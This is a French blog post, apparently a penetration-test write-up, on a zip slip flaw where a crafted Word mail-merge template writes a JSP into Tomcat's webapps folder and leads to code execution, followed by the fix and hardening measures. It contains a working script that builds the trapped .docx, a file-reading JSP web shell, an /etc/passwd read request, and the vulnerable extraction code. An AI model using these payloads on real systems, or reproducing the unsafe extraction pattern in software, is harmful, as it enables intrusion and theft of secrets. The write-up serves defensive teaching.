---
title: "Zip slip : d'un modèle Word à l'exécution de code sur Tomcat"
date: 2026-12-18
authors:
  - corentin
tags:
  - securite
  - java
excerpt: Un fichier .docx est une archive zip. Lors d'un test d'intrusion, un modèle de publipostage piégé a suffi à écrire une JSP dans le répertoire des webapps Tomcat, puis à exécuter des commandes sur le pod.
---

Une application métier propose du publipostage : l'utilisateur dépose un modèle Word, l'application le fusionne avec des données et produit des courriers ou des planches d'étiquettes. La fonctionnalité est banale. Elle repose pourtant sur une opération que l'on oublie facilement : un `.docx` est une archive zip, et l'application la décompresse sur le serveur.

Ce qui suit est le compte rendu d'un test d'intrusion chez un client, depuis le dépôt d'un modèle piégé jusqu'à l'exécution de commandes sur le pod, puis le correctif.

:::note[Anonymisation]
Le nom de l'application, les noms de classes métier, les noms d'hôtes et l'adressage ont été retirés ou remplacés. Le code présenté reprend la logique d'origine sans les identifiants internes.
:::

## Un .docx est un zip

Renommer un `.docx` en `.zip` et l'ouvrir suffit à s'en convaincre :

```text
[Content_Types].xml
_rels/.rels
word/document.xml
word/styles.xml
word/_rels/document.xml.rels
docProps/core.xml
```

Pour remplacer les champs de fusion, l'application extrait ces fichiers dans un dossier de travail, modifie `word/document.xml`, puis recompresse le tout. Chaque entrée de l'archive porte un nom, et ce nom devient un chemin sur le disque du serveur.

Or ce nom est entièrement choisi par la personne qui fabrique l'archive. Rien dans le format zip n'interdit une entrée nommée `../../../usr/local/tomcat/webapps/ROOT/read.jsp`.

## La ligne fautive

La décompression passait par une méthode utilitaire classique, construite sur `ZipInputStream` :

```java
public void unZip(String zipFile, String outputFolder) {
    byte[] buffer = new byte[1024];
    File folder = new File(outputFolder);
    if (!folder.exists()) {
        folder.mkdirs();
    }

    try (ZipInputStream zis = new ZipInputStream(new FileInputStream(zipFile))) {
        ZipEntry ze;
        while ((ze = zis.getNextEntry()) != null) {
            String fileName = ze.getName();
            File newFile = new File(outputFolder + File.separator + fileName);

            if (ze.isDirectory()) {
                newFile.mkdirs();
            } else {
                File parentDir = newFile.getParentFile();
                if (parentDir != null && !parentDir.exists()) {
                    parentDir.mkdirs();
                }
                try (FileOutputStream fos = new FileOutputStream(newFile)) {
                    int len;
                    while ((len = zis.read(buffer)) > 0) {
                        fos.write(buffer, 0, len);
                    }
                }
            }
            zis.closeEntry();
        }
    } catch (IOException ex) {
        LOG.error("Une exception inattendue s'est produite.", ex);
    }
}
```

Le nom de l'entrée est collé tel quel au dossier de travail :

```java
File newFile = new File(outputFolder + File.separator + fileName);
```

Les `../` présents dans `fileName` sont résolus par le système de fichiers au moment de l'écriture. Le `mkdirs()` sur le dossier parent crée au passage toute l'arborescence manquante. L'application écrit donc n'importe où, avec les droits du processus Tomcat.

Ce motif porte un nom depuis 2018 : **zip slip**, documenté par Snyk sur des milliers de projets. `ZipInputStream` ne filtre pas les noms d'entrée, c'est au code appelant de le faire.

## Le chemin d'appel

La lecture du code a permis de remonter la chaîne complète :

1. L'utilisateur lance une impression d'étiquettes.
2. Le service de publipostage écrit le modèle stocké en base sur le disque.
3. Il appelle `unZip` sur ce fichier, vers un dossier temporaire.
4. `unZip` construit le chemin hors du dossier et écrit le fichier.

`unZip` n'est appelée qu'à un seul endroit. En revanche, toutes les fonctions de publipostage passent par la même méthode de préparation du modèle. L'impression d'étiquettes n'est qu'une des portes d'entrée : courriers, étiquettes et exports déclenchent tous la décompression.

## Fabriquer le modèle piégé

L'outil `zip` en ligne de commande normalise les chemins et retire les `../` dans mes essais. Le module `zipfile` de Python, lui, écrit le nom fourni sans le modifier. Le script part d'un modèle valide, pour que l'application l'accepte, et y ajoute une entrée :

```bash
#!/usr/bin/env bash
# Usage : ./zipslip-poc.sh modele.docx piege.docx usr/local/tomcat/webapps/zipslip-poc/poc.txt
set -euo pipefail

SOURCE="$1"
DESTINATION="$2"
CIBLE="${3:-usr/local/tomcat/webapps/zipslip-poc/poc.txt}"

cp -f "$SOURCE" "$DESTINATION"

python3 -I - "$DESTINATION" "$CIBLE" <<'EOF'
import sys, zipfile, datetime
destination, cible = sys.argv[1], sys.argv[2]
# 12 remontées : les ../ en trop s'arrêtent à la racine
nom = "../" * 12 + cible
contenu = "zipslip PoC - " + datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S") + " - à supprimer"
with zipfile.ZipFile(destination, "a", zipfile.ZIP_DEFLATED) as z:
    z.writestr(nom, contenu)
EOF

# Vérification des entrées
python3 -I -c 'import sys,zipfile; [print(n) for n in zipfile.ZipFile(sys.argv[1]).namelist()]' "$DESTINATION"
```

Le nombre de remontées n'a pas besoin d'être exact. Sur un système POSIX, `..` à la racine reste à la racine : douze `../` couvrent n'importe quelle profondeur de dossier temporaire.

Le fichier reste un `.docx` valide. Word l'ouvre, l'application l'accepte comme modèle, et l'entrée supplémentaire est invisible pour qui n'inspecte pas l'archive.

## De l'écriture de fichier à l'exécution de code

### Premier palier : un fichier témoin

Le premier essai dépose un simple fichier texte horodaté dans un nouveau dossier `webapps/zipslip-poc/`. Avec le déploiement automatique actif, Tomcat détecte le dossier et le publie comme une nouvelle application. Le fichier devient accessible à l'adresse `https://<hote>/zipslip-poc/poc.txt`.

L'écriture arbitraire est démontrée, sans rien exécuter.

### Deuxième palier : une JSP

Tomcat compile et exécute toute JSP déposée dans une webapp au premier appel. Une écriture de fichier dans `webapps/` équivaut donc à une exécution de code. La preuve suivante dépose dans `webapps/ROOT/` une JSP de lecture de fichier :

```jsp
<%@ page import="java.nio.file.*" %><%
    String f = request.getParameter("f");
    if (f != null) {
        out.print("<pre>");
        out.print(new String(Files.readAllBytes(Paths.get(f))));
        out.print("</pre>");
    }
%>
```

```bash
./zipslip-poc.sh modele.docx piege.docx usr/local/tomcat/webapps/ROOT/read.jsp
```

Une fois le modèle déposé et une impression d'étiquettes lancée, `https://<hote>/read.jsp?f=/etc/passwd` renvoie le contenu du fichier. Une variante reposant sur `ProcessBuilder` exécute des commandes shell arbitraires sous l'identité du processus Tomcat. Depuis ce point, tout ce que lit l'application devient lisible : variables d'environnement, secrets montés dans le pod, configuration de connexion à la base.

Prérequis de l'attaque : pouvoir déposer un modèle de publipostage et lancer une impression. Aucune interaction d'un autre utilisateur n'est nécessaire.

## Le correctif

Le principe : résoudre le chemin réel de chaque entrée, puis refuser toute entrée qui tombe hors du dossier cible.

```java
try (ZipInputStream zis = new ZipInputStream(new FileInputStream(zipFile))) {
    File destDir = folder.getCanonicalFile();
    ZipEntry ze;

    while ((ze = zis.getNextEntry()) != null) {
        String fileName = ze.getName();
        File newFile = new File(destDir, fileName).getCanonicalFile();

        // Refuse une entrée qui sort du dossier (zip slip)
        if (!newFile.toPath().startsWith(destDir.toPath())) {
            throw new IOException("Entrée zip hors du dossier de destination : " + fileName);
        }
        // ... écriture inchangée
    }
}
```

Trois détails comptent dans ces lignes.

**`getCanonicalFile()` des deux côtés.** Le chemin de l'entrée est résolu, `../` et liens symboliques compris. Le dossier cible l'est aussi : sans cela, un dossier temporaire situé derrière un lien symbolique ferait échouer toutes les comparaisons.

**`Path.startsWith` et non `String.startsWith`.** La comparaison de `Path` porte sur des segments entiers. Une comparaison de chaînes considère que `/tmp/travail2/x` commence par `/tmp/travail`, et laisse donc passer une écriture dans un dossier voisin.

**Pas de filtre sur `..`.** Un `contains("..")` refuse des noms légitimes comme `rapport..v2.xml` et ne couvre pas les chemins absolus. La comparaison sur le chemin résolu couvre les deux cas.

Un point reste à traiter dans le code appelant. L'exception levée est interceptée par le `catch` existant, journalisée, et la méthode rend la main normalement. Le publipostage continue alors avec une extraction partielle. Propager l'erreur jusqu'à l'utilisateur, avec un refus explicite du modèle, rend la tentative visible et évite un document produit à moitié.

## Réduire l'impact au-delà du code

Le correctif ferme cette faille. Les mesures suivantes limitent ce qu'une faille du même type permettrait à l'avenir :

| Mesure | Effet |
|---|---|
| Système de fichiers racine en lecture seule (`readOnlyRootFilesystem: true`), avec un volume `emptyDir` pour les fichiers temporaires | Une écriture hors du dossier de travail échoue |
| Répertoire `webapps/` non modifiable par l'utilisateur qui exécute Tomcat | Le dépôt d'une JSP échoue même si l'écriture arbitraire existe |
| `autoDeploy="false"` sur le `Host` | Un nouveau dossier déposé dans `webapps/` n'est pas publié |
| Image sans shell ni utilitaires (distroless) | Une exécution de code obtenue offre moins d'outils |

Aucune de ces mesures ne remplace la validation des chemins. Chacune transforme une exécution de code en une écriture de fichier sans effet, ou en une erreur dans les journaux.

## Ce que je retiens

**Le nom d'un fichier est une donnée d'entrée.** On valide le contenu d'un upload, son type, sa taille. Les noms des entrées d'une archive passent plus facilement sous le radar, alors qu'ils proviennent de la même source.

**Un format de bureautique est un format d'archive.** `.docx`, `.xlsx`, `.pptx`, `.odt`, `.jar`, `.war`, `.epub` : tous sont des zip. Toute fonctionnalité qui traite l'un de ces formats côté serveur mérite une recherche des appels à `ZipInputStream`, `ZipFile` ou leurs équivalents.

**Comparer des chemins résolus.** La règle vaut au-delà des archives : tout `new File(base, saisie)` construit à partir d'une donnée externe suit le même raisonnement. Résoudre, puis comparer avec `Path.startsWith`.

**Une écriture silencieuse peut aussi écraser.** L'attaque décrite crée un fichier. La même faille aurait permis de remplacer une configuration ou une classe existante, avec des effets plus discrets qu'une JSP ajoutée.

## Sources

- [Snyk — Zip Slip Vulnerability](https://security.snyk.io/research/zip-slip-vulnerability)
- [OWASP — Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [CWE-22 — Improper Limitation of a Pathname to a Restricted Directory](https://cwe.mitre.org/data/definitions/22.html)
- [Apache Tomcat 10 — The Host Container, attribut autoDeploy](https://tomcat.apache.org/tomcat-10.1-doc/config/host.html)
